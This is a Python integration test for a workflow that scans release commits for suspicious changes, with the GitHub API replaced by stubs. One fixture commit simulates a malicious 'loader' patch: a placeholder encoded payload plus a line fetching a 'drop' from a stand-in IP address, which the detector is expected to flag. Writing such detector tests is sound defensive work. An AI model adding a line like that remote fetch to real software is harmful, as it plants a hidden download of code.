"""Integration test for the release_suspicion_check workflow with stubbed GitHub activities.

The real GitHub activities are replaced by same-named stubs, so the workflow runs
end-to-end on the in-process test worker without touching the network.
"""

import asyncio
from datetime import timedelta
from typing import Any

from mistralai import workflows
from mistralai.workflows.testing import create_test_worker

from worker.workflows.release_check import ReleaseSuspicionCheck

WORKFLOW_EXECUTION_TIMEOUT = timedelta(seconds=10)

BASE64_BLOB = "A" * 200
HTTP_URL_LINE = "+ response = httpx.get('http://203.0.113.9/drop')\n"


class FakeGitHub:
    """Canned answers for one repository with a two-commit release."""

    def __init__(self) -> None:
        self.languages: dict[str, int] = {"Python": 90000}
        self.tags: list[dict[str, Any]] = [
            {"name": "v1.0.0", "commit": {"sha": "tagsha1"}}
        ]
        self.commit_dates: dict[str, str] = {"v1.0.0": "2025-01-01T00:00:00Z"}
        self.commits_at_ref: list[dict[str, Any]] = [{"sha": "sha2"}, {"sha": "sha1"}]
        self.commit_details: dict[str, dict[str, Any]] = {
            "sha1": {
                "sha": "sha1",
                "commit": {
                    "message": "Update docs\n\nbody",
                    "author": {"name": "Alice"},
                    "committer": {"name": "Alice", "date": "2025-01-01T10:00:00Z"},
                },
                "files": [
                    {
                        "filename": "README.md",
                        "status": "modified",
                        "additions": 2,
                        "deletions": 1,
                        "patch": "+ new doc line\n- old doc line\n+ another\n",
                    }
                ],
            },
            "sha2": {
                "sha": "sha2",
                "commit": {
                    "message": "Add loader module",
                    "author": {"name": "Bob"},
                    "committer": {"name": "Bob", "date": "2025-01-02T10:00:00Z"},
                },
                "files": [
                    {
                        "filename": "src/loader.py",
                        "status": "added",
                        "additions": 2,
                        "deletions": 0,
                        "patch": f"+ PAYLOAD = '{BASE64_BLOB}'\n{HTTP_URL_LINE}",
                    }
                ],
            },
        }

    def stub_activities(self) -> list[Any]:
        fake = self

        @workflows.activity(name="github_fetch_repository")
        async def fetch_repository(repository: str) -> dict[str, Any]:
            return {"full_name": repository}

        @workflows.activity(name="github_fetch_languages")
        async def fetch_languages(repository: str) -> dict[str, int]:
            return fake.languages

        @workflows.activity(name="github_fetch_tags_page")
        async def fetch_tags_page(repository: str, page: int) -> list[dict[str, Any]]:
            return fake.tags if page == 1 else []

        @workflows.activity(name="github_fetch_commit_date")
        async def fetch_commit_date(repository: str, ref: str) -> str | None:
            return fake.commit_dates.get(ref)

        @workflows.activity(name="github_fetch_compare")
        async def fetch_compare(
            repository: str, base: str, head: str
        ) -> dict[str, Any]:
            raise AssertionError("compare is not used when no previous tag exists")

        @workflows.activity(name="github_fetch_commits_at_ref")
        async def fetch_commits_at_ref(
            repository: str, ref: str, per_page: int
        ) -> list[dict[str, Any]]:
            return fake.commits_at_ref

        @workflows.activity(name="github_fetch_commit_detail")
        async def fetch_commit_detail(repository: str, sha: str) -> dict[str, Any]:
            return fake.commit_details[sha]

        return [
            fetch_repository,
            fetch_languages,
            fetch_tags_page,
            fetch_commit_date,
            fetch_compare,
            fetch_commits_at_ref,
            fetch_commit_detail,
        ]


async def test_release_check_workflow(temporal_env: Any) -> None:
    fake = FakeGitHub()
    async with create_test_worker(
        temporal_env,
        workflows=[ReleaseSuspicionCheck],
        activities=fake.stub_activities(),
    ):
        handle = await temporal_env.client.start_workflow(
            "release_suspicion_check",
            {"repository": "owner/repo", "release_tag": "v1.0.0"},
            id="test-release-check",
            task_queue="test-task-queue",
            execution_timeout=WORKFLOW_EXECUTION_TIMEOUT,
        )
        result = await asyncio.wait_for(handle.result(), timeout=15)

    assert result["repository"] == "owner/repo"
    assert result["commit_count"] == 2
    assert result["suspicious_commit_count"] == 1

    findings = {finding["sha"]: finding for finding in result["commits"]}
    assert findings["sha1"]["change_types"] == ["comments"]
    assert findings["sha1"]["suspicious"] == []
    assert findings["sha2"]["change_types"] == ["minor code change"]
    assert any("opaque encoded data" in flag for flag in findings["sha2"]["suspicious"])
    assert any("suspicious URL" in flag for flag in findings["sha2"]["suspicious"])

    report = result["report_markdown"]
    assert "# Release check: `owner/repo` @ `v1.0.0`" in report
    assert "## Flagged commits" in report
    assert "opaque encoded data" in report
    assert findings["sha1"]["message"] in report


async def test_release_check_workflow_with_previous_tag(temporal_env: Any) -> None:
    fake = FakeGitHub()
    fake.tags = [
        {"name": "v1.1.0", "commit": {"sha": "tagsha2"}},
        {"name": "v1.0.0", "commit": {"sha": "tagsha1"}},
    ]
    fake.commit_dates = {
        "v1.1.0": "2025-02-01T00:00:00Z",
        "v1.0.0": "2025-01-01T00:00:00Z",
    }
    fake.commits_at_ref = [{"sha": "sha2"}]

    captured: dict[str, str] = {}

    activities = fake.stub_activities()

    @workflows.activity(name="github_fetch_compare")
    async def fetch_compare(repository: str, base: str, head: str) -> dict[str, Any]:
        captured["range"] = f"{base}...{head}"
        return {"commits": [{"sha": "sha1"}]}

    activities[4] = fetch_compare

    async with create_test_worker(
        temporal_env,
        workflows=[ReleaseSuspicionCheck],
        activities=activities,
    ):
        handle = await temporal_env.client.start_workflow(
            "release_suspicion_check",
            {"repository": "owner/repo", "release_tag": "v1.1.0"},
            id="test-release-check-range",
            task_queue="test-task-queue",
            execution_timeout=WORKFLOW_EXECUTION_TIMEOUT,
        )
        result = await asyncio.wait_for(handle.result(), timeout=15)

    assert captured["range"] == "v1.0.0...v1.1.0"
    assert result["previous_tag"] == "v1.0.0"
    assert result["range_description"] == "`v1.0.0` → `v1.1.0`"
    assert result["commit_count"] == 1
